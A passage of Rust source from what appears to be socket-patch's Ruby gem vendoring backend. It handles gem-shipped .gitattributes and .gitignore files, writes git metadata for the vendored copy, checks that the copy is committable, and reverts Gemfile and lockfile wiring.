    }
    let (pattern, rest) = match line.strip_prefix('"') {
        Some(quoted) => {
            let mut pattern: Vec<u8> = Vec::new();
            let mut bytes = quoted.bytes().enumerate();
            loop {
                match bytes.next()? {
                    (at, b'"') => {
                        break (
                            String::from_utf8_lossy(&pattern).into_owned(),
                            &quoted[at + 1..],
                        );
                    }
                    (_, b'\\') => pattern.push(match bytes.next()?.1 {
                        b'a' => 0x07,
                        b'b' => 0x08,
                        b'f' => 0x0c,
                        b'n' => b'\n',
                        b'r' => b'\r',
                        b't' => b'\t',
                        b'v' => 0x0b,
                        first @ b'0'..=b'3' => {
                            let mut value = u32::from(first - b'0');
                            for _ in 0..2 {
                                match bytes.next()?.1 {
                                    digit @ b'0'..=b'7' => {
                                        value = value * 8 + u32::from(digit - b'0');
                                    }
                                    _ => return None,
                                }
                            }
                            u8::try_from(value).ok()?
                        }
                        other => other,
                    }),
                    (_, byte) => pattern.push(byte),
                }
            }
        }
        None => {
            let end = line.find([' ', '\t']).unwrap_or(line.len());
            (line[..end].to_string(), &line[end..])
        }
    };
    (!pattern.starts_with('!')).then_some((pattern, rest))
}

/// Whether the `.gitattributes` text `rules` has git change the bytes of
/// one of `files` (paths relative to the directory that holds it) at
/// commit or checkout, read as git reads it under the uuid dir's
/// `* -text -filter -ident -working-tree-encoding`: for each file the last
/// line that names an attribute decides it, and a file the rules leave
/// alone keeps the uuid dir's. The conversions are `text` in any form but
/// `-text` (`!text` hands the file back to `core.autocrlf`), a `filter`
/// with a value, a `working-tree-encoding` that is set (a bare one makes
/// `git add` fail), and `ident`. `eol` alone does
/// nothing to a file that is not text, and `binary` is `-text`. A pattern
/// matches as in a `.gitignore`, except that one naming a directory does
/// not reach the files inside it.
///
/// Where git's answer depends on the checkout, or the pattern is one this
/// reader cannot match as git does, the rule is taken to convert: letter
/// case is ignored (as git does under `core.ignorecase`, the default on
/// macOS and Windows), and a pattern with a POSIX class (`[[:space:]]`) or
/// one the matcher refuses stands for every file.
fn converts_a_file(rules: &str, files: &[&str]) -> bool {
    const TEXT: usize = 0;
    const FILTER: usize = 1;
    const IDENT: usize = 2;
    const ENCODING: usize = 3;
    type Assignments = Vec<(usize, AttrState)>;
    // `None`: a pattern taken to match every file.
    let mut lines: Vec<(Option<ignore::gitignore::Gitignore>, Assignments)> = Vec::new();
    // Git skips a byte order mark at the head of the file.
    for line in crate::formats::text::strip_bom(rules).lines() {
        let Some((pattern, words)) = attributes_line(line) else {
            continue;
        };
        if pattern.ends_with('/') {
            continue; // names directories only
        }
        let mut assignments: Assignments = Vec::new();
        for word in words.split([' ', '\t']).filter(|word| !word.is_empty()) {
            // A value after `-attr` or `!attr` is dropped, as git drops it.
            let (name, value) = match word.split_once('=') {
                Some((name, _)) => (name, true),
                None => (word, false),
            };
            let (name, state) = if let Some(name) = name.strip_prefix('-') {
                (name, AttrState::Unset)
            } else if let Some(name) = name.strip_prefix('!') {
                (name, AttrState::Unspecified)
            } else if value {
                (name, AttrState::Value)
            } else {
                (name, AttrState::Set)
            };
            match name {
                "text" => assignments.push((TEXT, state)),
                "filter" => assignments.push((FILTER, state)),
                "ident" => assignments.push((IDENT, state)),
                "working-tree-encoding" => assignments.push((ENCODING, state)),
                "binary" if state == AttrState::Set => {
                    assignments.push((TEXT, AttrState::Unset));
                }
                _ => {}
            }
        }
        if assignments.is_empty() {
            continue;
        }
        // The pattern alone is a `.gitignore` line with the same meaning,
        // once a leading `#` cannot be read as a comment (a quoted pattern
        // may start with one; a negation was ruled out above).
        let pattern = match pattern.strip_prefix('#') {
            Some(rest) => format!("\\#{rest}"),
            None => pattern,
        };
        let mut builder = ignore::gitignore::GitignoreBuilder::new("");
        let readable = !pattern.contains("[[:")
            && builder.case_insensitive(true).is_ok()
            && builder.add_line(None, &pattern).is_ok();
        let matcher = match readable {
            true => builder.build().ok(),
            false => None,
        };
        lines.push((matcher, assignments));
    }
    files.iter().any(|file| {
        let mut state: [Option<AttrState>; 4] = [None; 4];
        for (matcher, assignments) in &lines {
            let matches = matcher
                .as_ref()
                .is_none_or(|matcher| matcher.matched(Path::new(file), false).is_ignore());
            if matches {
                for (attr, value) in assignments {
                    state[*attr] = Some(*value);
                }
            }
        }
        matches!(
            state[TEXT],
            Some(AttrState::Set | AttrState::Value | AttrState::Unspecified)
        ) || state[FILTER] == Some(AttrState::Value)
            || state[IDENT] == Some(AttrState::Set)
            // A bare `working-tree-encoding` is no encoding: git refuses
            // to add the file at all, so it is emptied as well.
            || matches!(state[ENCODING], Some(AttrState::Set | AttrState::Value))
    })
}

/// A file of git's own that a patched gem ships inside its tree, which
/// git reads at any depth and, for the files below it, ahead of the uuid
/// dir's.
#[derive(Clone, Copy)]
enum ShippedFile {
    /// `.gitignore`: its rules keep files of the copy out of the commit.
    Gitignore,
    /// `.gitattributes`: its rules change the bytes git commits or checks
    /// out (#2483).
    Gitattributes,
}

/// Both kinds, in the order they are emptied and reported.
const SHIPPED_FILES: [ShippedFile; 2] = [ShippedFile::Gitignore, ShippedFile::Gitattributes];

impl ShippedFile {
    /// The advisory for the files of this kind (`emptied`) that were
    /// emptied in the copy of `name`: `ships` and `copy` word it for the
    /// gem's own tree or its platform trees. `None` when none was.
    fn neutralized_warning(
        self,
        name: &str,
        ships: &str,
        copy: &str,
        emptied: &[String],
    ) -> Option<VendorWarning> {
        if emptied.is_empty() {
            return None;
        }
        let files = super::npm_dir::summarize_rules(emptied);
        Some(match self {
            ShippedFile::Gitignore => VendorWarning::new(
                GITIGNORE_NEUTRALIZED,
                format!(
                    "{name}: the patched {ships} own `.gitignore` ({files}), whose rules would \
                     keep git from committing files of the vendored {copy}; emptied in the \
                     vendored copy (commit it)"
                ),
            ),
            ShippedFile::Gitattributes => VendorWarning::new(
                GITATTRIBUTES_NEUTRALIZED,
                format!(
                    "{name}: the patched {ships} own `.gitattributes` ({files}), whose rules \
                     would have git change the bytes of files of the vendored {copy} at commit \
                     or checkout; emptied in the vendored copy (commit it)"
                ),
            ),
        })
    }

    fn name(self) -> &'static str {
        match self {
            ShippedFile::Gitignore => ".gitignore",
            ShippedFile::Gitattributes => ".gitattributes",
        }
    }

    /// The files of this kind in the tree at `root` that are to be
    /// emptied, as path and path relative to `root`: every one (`every`),
    /// or each one `recorded` holds empty or, when it does not hold it as
    /// shipped, whose rules act on a file of the tree. An empty one and
    /// one the patch rewrites (`patched`) are never among them.
    fn shipped_in(
        self,
        root: &Path,
        patched: &[String],
        every: bool,
        recorded: Option<&std::collections::BTreeMap<String, String>>,
    ) -> std::io::Result<Vec<(PathBuf, String)>> {
        let mut found: Vec<(PathBuf, String)> = Vec::new();
        let mut all: Vec<String> = Vec::new();
        // Links are not followed (and none is extracted): only the
        // regular files of the tree itself.
        for entry in crate::utils::fs::walk_dir(root).sort_by_file_name() {
            let entry = entry?;
            if !entry.file_type().is_file() {
                continue;
            }
            let rel = entry
                .path()
                .strip_prefix(root)
                .map_err(std::io::Error::other)?
                .to_string_lossy()
                .replace('\\', "/");
            if entry.file_name() == self.name()
                && entry.metadata()?.len() != 0
                && !patched.contains(&rel)
            {
                found.push((entry.path().to_path_buf(), rel.clone()));
            }
            all.push(rel);
        }
        let empty_hash = crate::utils::digest::sha256_hex_of(b"");
        let mut shipped: Vec<(PathBuf, String)> = Vec::new();
        for (path, rel) in found {
            let wanted = match recorded.and_then(|inventory| inventory.get(&rel)) {
                _ if every => true,
                Some(hash) if *hash == empty_hash => true,
                Some(hash)
                    if *hash == crate::utils::digest::sha256_hex_of(&std::fs::read(&path)?) =>
                {
                    false
                }
                _ => {
                    // The files at or below the directory of this one.
                    let below = rel.strip_suffix(self.name()).unwrap_or_default();
                    let files: Vec<&str> = all
                        .iter()
                        .filter_map(|file| file.strip_prefix(below))
                        .collect();
                    self.acts_on(&path, &files)
                }
            };
            if wanted {
                shipped.push((path, rel));
            }
        }
        Ok(shipped)
    }

    /// Whether the file at `path` acts on one of `files`, the files at or
    /// below its directory. An unreadable one does not.
    fn acts_on(self, path: &Path, files: &[&str]) -> bool {
        match self {
            ShippedFile::Gitignore => hides_a_file(path, files),
            ShippedFile::Gitattributes => std::fs::read(path)
                .is_ok_and(|rules| converts_a_file(&String::from_utf8_lossy(&rules), files)),
        }
    }
}

/// The paths a patch record's `files` name, relative to the gem's tree.
fn patched_paths(files: &HashMap<String, PatchFileInfo>) -> Vec<String> {
    files
        .keys()
        .map(|key| normalize_file_path(key).to_string())
        .collect()
}

/// Empty the `.gitignore` or `.gitattributes` files (`kind`) a patched gem
/// ships inside `tree` (the gem's own tree, or one platform gem's) that
/// `which` names. Git reads one at any depth, and for the files below it
/// its rules win over the uuid dir's: a `*.so` or `*.lock` rule the gem's
/// own repository used would leave a file of the copy out of the commit,
/// and a `*.rb text eol=lf` over a file with CRLF line endings would have
/// git commit other bytes than the ledger records, with no rule of the
/// project's to remove. The file stays, empty, so the tree keeps the
/// gem's file list — the way the Composer backend neutralises the filters
/// of a mirrored copy. Done while the tree is staged, so the ledger's
/// inventory and `repair`'s restore see the same bytes.
///
/// One the patch itself rewrites is left as the patch has it (its hash is
/// the record's); what a `.gitignore` of the patch ignores is then for
/// [`keep_copy_committable`] to refuse. Returns the paths emptied,
/// relative to `tree`.
async fn empty_shipped(
    kind: ShippedFile,
    tree: &Path,
    files: &HashMap<String, PatchFileInfo>,
    which: Shipped<'_>,
) -> std::io::Result<Vec<String>> {
    let root = tree.to_path_buf();
    let patched = patched_paths(files);
    let (every, recorded) = match which {
        Shipped::Every => (true, None),
        Shipped::Hiding { recorded } => (false, recorded.cloned()),
    };
    let shipped = tokio::task::spawn_blocking(move || {
        kind.shipped_in(&root, &patched, every, recorded.as_ref())
    })
    .await
    .map_err(std::io::Error::other)??;
    let mut emptied = Vec::new();
    for (path, rel) in shipped {
        atomic_write_bytes_preserving_mode(&path, b"").await?;
        emptied.push(rel);
    }
    Ok(emptied)
}

/// [`gem_service_copy`] for a gem the lock pins as platform gems: the copy
/// is the verified patched gem of each of `platforms`, each from its own
/// patch in `builds`, staged in full and then swapped into place, so a
/// failure leaves any pre-existing (possibly live-wired) copy untouched
/// and no husk behind. The uuid dir's git metadata is the caller's to
/// write ([`restore_uuid_metadata`]): `copy_dir` may itself sit in a stage
/// (`repair`'s restore). Returns what the ledger records of each tree.
#[allow(clippy::too_many_arguments)]
pub(super) async fn gem_platform_service_copy(
    service: Option<&VendorServiceConfig>,
    record: &PatchRecord,
    name: &str,
    platforms: &[String],
    builds: &[GemBuildPatch<'_>],
    copy_dir: &Path,
    uuid_dir: &Path,
    unwind_uuid_dir: bool,
    recorded: Option<&std::collections::BTreeMap<String, String>>,
    warnings: &mut Vec<VendorWarning>,
) -> Result<Vec<GemBuildEntry>, Box<VendorOutcome>> {
    let cfg = service
        .filter(|cfg| cfg.service_enabled())
        .ok_or_else(|| Box::new(super::service_fetch::required()))?;
    let stage = stage_dir_for(copy_dir);
    let _ = remove_tree(&stage).await;
    let (staged, built) =
        match stage_platform_builds(cfg, record, name, platforms, builds, &stage, recorded).await {
            Ok(staged) => staged,
            Err(outcome) => {
                cleanup_failed_stage(&stage, uuid_dir, unwind_uuid_dir).await;
                return Err(outcome);
            }
        };
    if let Err(e) = swap_stage_into_place(&stage, copy_dir).await {
        cleanup_failed_stage(&stage, uuid_dir, unwind_uuid_dir).await;
        return Err(ServicePolicy::Refused.hard(
            "vendor_prebuilt_write_failed",
            format!("cannot move the extracted platform gems into place: {e}"),
        ));
    }
    warnings.extend(staged);
    Ok(built)
}

/// The patches a copy vendored as platform gems is restored from, as the
/// ledger entry `entry` records them: the patch of each tree, with the
/// record it was vendored with. `Err` says why the copy cannot be restored
/// from the ledger alone: an entry an earlier development build wrote
/// names platforms and no patch of their own.
pub(super) fn recorded_builds(entry: &VendorEntry) -> Result<Vec<GemBuildPatch<'_>>, String> {
    if entry.gem_builds.is_empty() {
        return Err(
            "this copy was vendored by an earlier build, which recorded no patch for its \
             platform gems; run `socket-patch scan --mode vendored` to vendor it again (or \
             restore the committed directory from version control)"
                .to_string(),
        );
    }
    entry
        .gem_builds
        .iter()
        .map(|built| match &built.record {
            Some(record) => Ok(GemBuildPatch {
                platform: built.platform.as_str(),
                record,
            }),
            None => Err(format!(
                "the ledger holds no patch record for the `{}` platform gem",
                built.platform
            )),
        })
        .collect()
}

/// `<uuid>/.gitignore` of a vendored gem: re-includes everything under
/// the uuid dir against the project's own ignore rules. A prebuild's tree
/// holds the compiled extension (`*.so`, `*.bundle`, `*.dll`, a JRuby
/// gem's `*.jar`), which stock ignore templates name, and so do files a
/// gem's own tree ships (the `.rspec` of GitHub's `Rails.gitignore`,
/// #2348).
const UUID_GITIGNORE: &str = "!*\n";

/// Rewrite `<uuid>/.gitignore` ([`UUID_GITIGNORE`]) and
/// `<uuid>/.gitattributes` of a vendored gem when absent or different,
/// with the writer every backend that commits binaries shares: the
/// attributes keep a project rule such as `*.so filter=lfs`, or an EOL
/// conversion, from changing the bytes git commits. Neither file is part
/// of the copy, so writing them is no rebuild. `true` when either was
/// rewritten.
pub(crate) async fn restore_uuid_metadata(uuid_dir: &Path) -> std::io::Result<bool> {
    super::npm_dir::write_uuid_metadata(uuid_dir, UUID_GITIGNORE).await
}

/// Ask git whether it would commit every file of the copy just written
/// (`inventory`: the copy's files, the gem's own tree or its platform
/// trees) and the uuid dir's `.gitignore` and `.gitattributes`. A rule the
/// `.gitignore` cannot override refuses `vendor_artifact_gitignored`, and
/// the caller unwinds; git failing to answer is only a warning. Nothing is
/// asked without an inventory, whose absence is already reported.
async fn keep_copy_committable(
    project_root: &Path,
    copy_rel: &str,
    inventory: Option<&std::collections::BTreeMap<String, String>>,
    warnings: &mut Vec<VendorWarning>,
) -> Result<(), VendorOutcome> {
    let Some(inventory) = inventory else {
        return Ok(());
    };
    let mut paths: Vec<String> = inventory
        .keys()
        .map(|file| format!("{copy_rel}/{file}"))
        .collect();
    if let Some((uuid_dir_rel, _)) = copy_rel.rsplit_once('/') {
        paths.push(format!("{uuid_dir_rel}/.gitignore"));
        paths.push(format!("{uuid_dir_rel}/.gitattributes"));
    }
    match super::npm_dir::gitignore_probe(project_root, &paths).await {
        Ok(Some(rules)) => Err(refused(
            super::npm_dir::GITIGNORED,
            super::npm_dir::gitignored_detail(copy_rel, &rules),
        )),
        Ok(None) => Ok(()),
        Err(why) => {
            warnings.push(VendorWarning::new(
                super::npm_dir::GITIGNORE_UNCHECKED,
                super::npm_dir::gitignore_unchecked_detail(copy_rel, &why),
            ));
            Ok(())
        }
    }
}

/// A copy of the gem's own tree that git would not commit whole.
const COPY_GITIGNORED: &str = "vendor_gem_copy_gitignored";

/// The advisory for a copy (`copy_rel`) of a gem's own tree that an
/// earlier release vendored, when git would still leave a file of it out
/// of the commit now that the uuid dir has its `.gitignore`: a
/// `.gitignore` the gem ships, which that release kept as shipped, wins
/// below it. The copy and its ledger inventory agree as they are, so
/// nothing is rewritten; `git add -f` commits the files. `None` when git
/// would commit every file, or cannot say.
async fn shipped_rules_warning(project_root: &Path, copy_rel: &str) -> Option<VendorWarning> {
    let inventory = super::verify::compute_dir_inventory(&project_root.join(copy_rel))
        .await
        .ok()?;
    let paths: Vec<String> = inventory
        .keys()
        .map(|file| format!("{copy_rel}/{file}"))
        .collect();
    let rules = super::npm_dir::gitignored(project_root, &paths).await?;
    Some(VendorWarning::new(
        COPY_GITIGNORED,
        format!(
            "git would not commit every file of the vendored copy at {copy_rel} ({rules}): a \
             `.gitignore` the gem ships still applies inside it, so a fresh clone would fail \
             `vendor --check`. Run `git add -f {copy_rel}` and commit to keep the whole copy"
        ),
    ))
}

/// A copy that still holds a `.gitattributes` the gem ships whose rules
/// convert a file of it.
const COPY_GITATTRIBUTES: &str = "vendor_gem_copy_gitattributes";

/// The advisory for an in-sync copy (`copy_rel`: the gem's own tree, or
/// one tree per platform in `platforms`) that an earlier release vendored
/// with a `.gitattributes` the gem ships left as shipped, when its rules
/// convert a file of the copy (#2483): git commits or checks out other
/// bytes than the ledger records, and `repair` restores the copy as
/// recorded, rules included. The copy and its ledger inventory agree as
/// they are, so nothing is rewritten here; vendoring the copy afresh
/// empties the file. `None` when no such file is left, or the copy cannot
/// be read.
async fn shipped_attributes_warning(
    copy_dir: &Path,
    copy_rel: &str,
    platforms: &[String],
    builds: &[GemBuildPatch<'_>],
    files: &HashMap<String, PatchFileInfo>,
) -> Option<VendorWarning> {
    let copy_dir = copy_dir.to_path_buf();
    let patched = patched_paths(files);
    // Each platform's tree with the files its own patch rewrites (the
    // gem's patch stands in for a platform the run has no patch for).
    let trees: Vec<(String, Vec<String>)> = platforms
        .iter()
        .map(|platform| {
            let own = builds.iter().find(|build| build.platform == platform);
            let patched = own.map_or_else(
                || patched.clone(),
                |build| patched_paths(&build.record.files),
            );
            (platform.clone(), patched)
        })
        .collect();
    let shipped = tokio::task::spawn_blocking(move || {
        let kind = ShippedFile::Gitattributes;
        if trees.is_empty() {
            let found = kind.shipped_in(&copy_dir, &patched, false, None)?;
            return Ok(found.into_iter().map(|(_, rel)| rel).collect());
        }
        let mut shipped: Vec<String> = Vec::new();
        for (platform, patched) in &trees {
            let found = kind.shipped_in(&copy_dir.join(platform), patched, false, None)?;
            shipped.extend(
                found
                    .into_iter()
                    .map(|(_, rel)| format!("{platform}/{rel}")),
            );
        }
        Ok::<_, std::io::Error>(shipped)
    })
    .await
    .ok()?
    .ok()?;
    if shipped.is_empty() {
        return None;
    }
    Some(VendorWarning::new(
        COPY_GITATTRIBUTES,
        format!(
            "git may change the bytes of files of the vendored copy at {copy_rel} at commit or \
             checkout: a `.gitattributes` the gem ships ({}) still applies inside it, so a \
             fresh clone can fail `vendor --check`. Delete {copy_rel} and run `socket-patch scan \
             --mode vendored` again to vendor the copy without those rules, then commit it",
            super::npm_dir::summarize_rules(&shipped)
        ),
    ))
}

/// A dry run's check of a gem the lock pins as platform gems: the whole
/// download, verification and unpacking of [`gem_platform_service_copy`],
/// into a scratch directory.
async fn preview_platform_builds(
    service: Option<&VendorServiceConfig>,
    record: &PatchRecord,
    name: &str,
    platforms: &[String],
    builds: &[GemBuildPatch<'_>],
) -> Result<(), Box<VendorOutcome>> {
    if let Some(outcome) = service_offline_conflict(service) {
        return Err(Box::new(outcome));
    }
    let cfg = service
        .filter(|cfg| cfg.service_enabled())
        .ok_or_else(|| Box::new(super::service_fetch::required()))?;
    let scratch = tempfile::tempdir()
        .map_err(|e| Box::new(refused("vendor_prebuilt_extract_failed", e.to_string())))?;
    stage_platform_builds(cfg, record, name, platforms, builds, scratch.path(), None)
        .await
        .map(|_| ())
}

/// Acquire a verified service copy without replacing the prior copy on
/// failure: the gem's own tree, or one patched platform gem's tree per
/// platform in `platforms` when the lock pins the gem as platform gems,
/// each from its own patch in `builds`; then the uuid dir's git metadata
/// (see [`restore_uuid_metadata`]). Returns what the ledger records of
/// the platform trees (none for the gem's own tree).
#[allow(clippy::too_many_arguments)]
async fn materialise_patched_copy(
    purl: &str,
    copy_dir: &Path,
    uuid_dir: &Path,
    name: &str,
    platforms: &[String],
    builds: &[GemBuildPatch<'_>],
    record: &PatchRecord,
    unwind_uuid_dir: bool,
    service: Option<&VendorServiceConfig>,
    warnings: &mut Vec<VendorWarning>,
) -> Result<(ApplyResult, Vec<GemBuildEntry>), Box<VendorOutcome>> {
    let mut built = Vec::new();
    match platforms {
        [] => {
            gem_service_copy(
                service,
                record,
                name,
                copy_dir,
                uuid_dir,
                unwind_uuid_dir,
                None,
                warnings,
            )
            .await?
        }
        platforms => {
            built = gem_platform_service_copy(
                service,
                record,
                name,
                platforms,
                builds,
                copy_dir,
                uuid_dir,
                unwind_uuid_dir,
                None,
                warnings,
            )
            .await?;
        }
    }
    if let Err(e) = restore_uuid_metadata(uuid_dir).await {
        if unwind_uuid_dir {
            let _ = remove_tree(uuid_dir).await;
            prune_empty_vendor_levels(uuid_dir).await;
        }
        return Err(ServicePolicy::Refused.hard(
            "vendor_prebuilt_write_failed",
            format!(
                "cannot write the git metadata of {}: {e}",
                uuid_dir.display()
            ),
        ));
    }
    let held = files_beside_stub(&record.files, name);
    Ok((already_patched_result(purl, copy_dir, &held), built))
}

/// Revert a gem vendor entry: restore the Gemfile line / delete the managed
/// block, splice the lock's spec block back into GEM specs (sorted), the
/// original DEPENDENCIES entry back in and the registry CHECKSUMS line back
/// over the bare path form, then remove the validated uuid dir.
/// A fragment that no longer looks like what vendor wrote — a hand edit, a
/// `bundle update`, a newer vendor run — gets a `vendor_lock_entry_drifted`
/// warning, and then neither file is written: the Gemfile and the lock are
/// reverted together or not at all (#988). When neither file names the copy
/// dir any more (`bundle remove`, a move to another release), such a
/// fragment warns `vendor_lock_entry_removed` instead: neither file is
/// written then either, and the copy is removed (#2325).
pub async fn revert_gem(entry: &VendorEntry, project_root: &Path, dry_run: bool) -> RevertOutcome {
    revert_gem_opts(entry, project_root, RevertOpts::new(dry_run)).await
}

/// [`revert_gem`] with full [`RevertOpts`]: `keep_artifact` skips ONLY the
/// artifact deletion; the wiring restore — and the empty-wiring refusal,
/// which applies under `keep_artifact` too — runs unchanged.
///
/// LOSSINESS GUARD (the [`RevertOutcome`] contract every backend honors): a
/// record left alone as genuine drift keeps the artifact dir (and the caller
/// keeps the ledger entry) — the Gemfile `path:` or the lock's PATH section
/// may still route through it, and the entry holds the only pre-vendor
/// originals. A record whose live state already equals its reverted state
/// is convergence, not drift, and stays silent (LIVENESS CONTRACT), so an
/// earlier partial revert or a `bundle update` regeneration never wedges
/// the entry forever.
pub async fn revert_gem_opts(
    entry: &VendorEntry,
    project_root: &Path,
    opts: RevertOpts,
) -> RevertOutcome {
    let mut outcome = unwire_gem(entry, project_root, opts).await;
    // Another lock resolved from the same Gemfile is not written: say
    // which one still names the copy this revert unwired (#2715). Drift
    // leaves the pair as it was, on a dry run too; a copy kept for a
    // residual reference is unwired all the same.
    if outcome.success && !outcome.drift_skipped() {
        outcome
            .warnings
            .extend(other_lock_warnings(project_root, &entry.uuid, Step::Unwired).await);
    }
    outcome
}

/// [`revert_gem_opts`] without its look at the project's other locks.
async fn unwire_gem(entry: &VendorEntry, project_root: &Path, opts: RevertOpts) -> RevertOutcome {
    // SECURITY: state.json is committed and tamper-able; the uuid keys the
    // directory we are about to delete. Anything but the canonical uuid
    // grammar is rejected fail-closed before any disk access.
    let Some(uuid_dir_rel) = vendor_uuid_dir_rel("gem", &entry.uuid) else {
        return RevertOutcome::failed(format!(
            "refusing revert: non-canonical patch uuid {:?}",
            entry.uuid
        ));
    };
    let mut warnings = Vec::new();

    // Fail-closed guard: an entry with NO wiring records (one an older
    // socket-patch repair re-synthesized from the lockfiles, or a
    // hand-stripped state.json) must not "succeed" by deleting the artifact — the
    // Gemfile `path:` and the lock's PATH section would keep pointing at
    // the removed dir and the next `bundle install` hard-fails. Refuse
    // loudly with the manual cleanup steps instead. (Every entry
    // `vendor_gem` records carries at least the Gemfile + lock records.)
    // NOT skipped under `keep_artifact`: a
    // preserve-state revert that cannot restore the wiring must not report
    // the system restored while the pair edit still wires the vendored dir
    // in — the patch would silently stay applied.
    if entry.wiring.is_empty() {
        let name = parse_gem_purl(&entry.base_purl)
            .map(|(n, _)| n.into_owned())
            .unwrap_or_else(|| "<unknown>".to_string());
        return RevertOutcome::failed(format!(
            "vendor_wiring_unknown: the ledger records no wiring for `{name}` (an \
             entry without recoverable originals); refusing to delete {} and \
             strand the pair edit — manually remove the `path:` option (or the socket-patch \
             managed block) for `{name}` from the Gemfile, restore its registry entry in \
             Gemfile.lock (or delete the lock and re-run `bundle install`), then delete \
             {uuid_dir_rel} and this state.json entry",
            entry.artifact.path
        ));
    }

    // A gem committed as its archive, for a Bazel hub.
    if bazel::is_archive(entry) {
        return bazel::revert(entry, project_root, &uuid_dir_rel, opts).await;
    }

    // Wiring is restored in reverse application order: lock first, Gemfile
    // last (the mirror image of vendor's Gemfile-then-lock). Every record is
    // planned against in-memory text first and nothing is written unless
    // none drifted: the Gemfile `path:` and the lock's PATH section must
    // move together, or bundler refuses the pair on every frozen install
    // (#988).
    let Some((name, version)) = parse_gem_purl(&entry.base_purl) else {
        return RevertOutcome::failed(format!("not a gem purl: {}", entry.base_purl));
    };
    let own = OwnGem {
        entry,
        name: name.into_owned(),
        version: version.into_owned(),
    };
    let needle = PathNeedle::keep(&uuid_dir_rel);
    let mut files = match RevertFiles::for_entry(project_root, &own.name, false, |text| {
        needle.found_in(text) || names_a_vendored_copy_of(text, &own.name, &own.version)
    })
    .await
    {
        Ok(files) => files,
        Err(error) => return RevertOutcome::failed(error),
    };
    // Whether either file still names the entry's copy dir, or a copy of
    // this gem under another patch uuid (a re-vendor that was interrupted,
    // a merge that kept an older ledger: this entry may hold the only
    // pre-vendor originals of that wiring), in any spelling and any case.
    // Read before any record is reverted, so that only the user's own edits
    // count. A file that cannot be read may name one.
    let (manifest_name, lock_name) = (files.manifest_name, files.lock_name);
    let mut referenced = false;
    for name in [GEMFILE_LOCK, GEMFILE] {
        referenced |= match files.text(name).await {
            Ok(Some(file)) => {
                needle.found_in(file.text())
                    || names_a_vendored_copy_of(file.text(), &own.name, &own.version)
            }
            Ok(None) => false,
            Err(_) => true,
        };
    }
    let mut drifted = false;
    let mut removed = false;
    for w in entry.wiring.iter().rev() {
        let restored = match w.kind.as_str() {
            LOCK_WIRING_KIND => revert_lock_record(&mut files, w, &own).await,
            LOCK_CHECKSUM_WIRING_KIND => revert_lock_checksum_record(&mut files, w, &own).await,
            GEMFILE_WIRING_KIND => revert_gemfile_record(&mut files, w, &own).await,
            _ => {
                warnings.push(VendorWarning::new(
                    "vendor_lock_entry_drifted",
                    format!("unrecognized wiring kind {:?}; fragment left alone", w.kind),
                ));
                continue;
            }
        };
        let key = w.key_label();
        let physical = if w.kind == GEMFILE_WIRING_KIND {
            manifest_name
        } else {
            lock_name
        };
        match restored {
            Ok(RecordRevert::Done) => {}
            // REMOVED, not drift (#2325): the user dropped the gem (`bundle
            // remove`) or moved it to another release, and bundler took
            // every fragment that routed through the copy out with it. With
            // neither file naming the copy dir any more there is nothing to
            // restore and nothing of the user's to protect, so the revert
            // converges: the pair is theirs and stays as found, and the copy
            // goes.
            Ok(RecordRevert::Drifted) if !referenced => {
                removed = true;
                // The selected files have moved on, but another pair may
                // still need the copy. Its residual warning explains the
                // keep without claiming the gem was removed everywhere.
                if files.residual.is_some() && !opts.keep_artifact {
                    continue;
                }
                warnings.push(VendorWarning::new(
                    super::LOCK_ENTRY_REMOVED_CODE,
                    format!(
                        "{} no longer carries what vendor wrote for {key}, and neither \
                         {manifest_name} nor {lock_name} names a vendored copy of the gem \
                         any more (it was removed from this pair, moved to another \
                         release or pointed at another source); nothing to restore",
                        physical
                    ),
                ));
            }
            Ok(RecordRevert::Drifted) => {
                drifted = true;
                warnings.push(VendorWarning::new(
                    "vendor_lock_entry_drifted",
                    format!(
                        "{} no longer carries what vendor wrote for {key}; left \
                         alone, and neither {manifest_name} nor {lock_name} was changed",
                        physical
                    ),
                ));
            }
            // A missing wired file cannot still route through the copy dir:
            // reported, but not drift — the artifact may still be removed.
            Ok(RecordRevert::FileMissing) => warnings.push(VendorWarning::new(
                "vendor_lockfile_missing",
                format!(
                    "{} is missing; the {key} entry cannot be restored",
                    physical
                ),
            )),
            Err(e) => {
                return RevertOutcome {
                    kept_artifact: false,
                    success: false,
                    warnings,
                    error: Some(if manifest_name == GEMFILE {
                        e
                    } else {
                        format!("while reverting {physical}: {e}")
                    }),
                };
            }
        }
    }

    let outcome = RevertOutcome {
        kept_artifact: false,
        success: true,
        warnings,
        error: None,
    };
    // All-or-nothing: a drifted record, or one with nothing left to
    // restore, leaves every file as found. A record of a kind this build
    // cannot read still lets the known ones restore (forward
    // compatibility); its warning keeps the artifact below.
    if !drifted && !removed && !opts.dry_run {
        if let Err(e) = files.write_changed().await {
            return RevertOutcome {
                success: false,
                error: Some(e),
                ..outcome
            };
        }
    }
    files.finish(outcome, &uuid_dir_rel, opts).await
}

/// Whether a line of `text` (a Gemfile or a Gemfile.lock) names a
/// socket-patch copy of the gem `name` at `version` under any patch uuid:
/// a path below `.socket/vendor/gem/` with a `<name>-<version>` segment
/// (the copy dir, or a platform copy `<name>-<version>-<platform>`), in any
/// spelling and any ASCII case. Errs towards `true`: the caller keeps an
/// artifact and a ledger entry while it holds.
fn names_a_vendored_copy_of(text: &str, name: &str, version: &str) -> bool {
    let vendor_dir = PathNeedle::keep(".socket/vendor/gem");
    let segment = format!("/{name}-{version}").to_ascii_lowercase();
    text.split('\n')
        .filter(|line| vendor_dir.found_in(line))
        .any(|line| {
            let line = canonical_path_text(line).to_ascii_lowercase();
            line.match_indices(&segment).any(|(at, _)| {
                // `rack-3.2.6` is not `rack-3.2.60` or `rack-3.2.6.1`.
                !line[at + segment.len()..]
                    .starts_with(|c: char| c.is_ascii_alphanumeric() || c == '.')
            })
        })
}

// ── Gemfile editing ──────────────────────────────────────────────────────────

/// The planned Gemfile edit.
#[derive(Debug)]
enum GemfilePlan {
    /// The gem is declared on a safe single top-level line: rewrite it in
    /// place (quote style preserved).
    Rewrite {
        /// The index of the declaration's line in the Gemfile, split at
        /// `\n`. The edit goes there: the same line may stand above it as
        /// text (#2582).
        line: usize,
        original_line: String,
        new_line: String,
    },
    /// The declaration already carries OUR OWN `path:` wiring from an older
    /// patch uuid (a patch update changes the uuid, never the purl):
    /// repoint it at the new copy in place, everything else on the line
    /// byte-preserved. The wiring record carries `original: None` — the true
    /// pre-vendor line lives in the ledger entry being replaced and the
    /// caller carries it forward by wiring identity (`persist_vendor_entry`);
    /// recording the old-uuid line would make a later revert "restore" a
    /// dangling vendor pointer. `managed_block` is `Some(updated block)` when
    /// the line sits inside our managed fence (the transitive-gem form): the
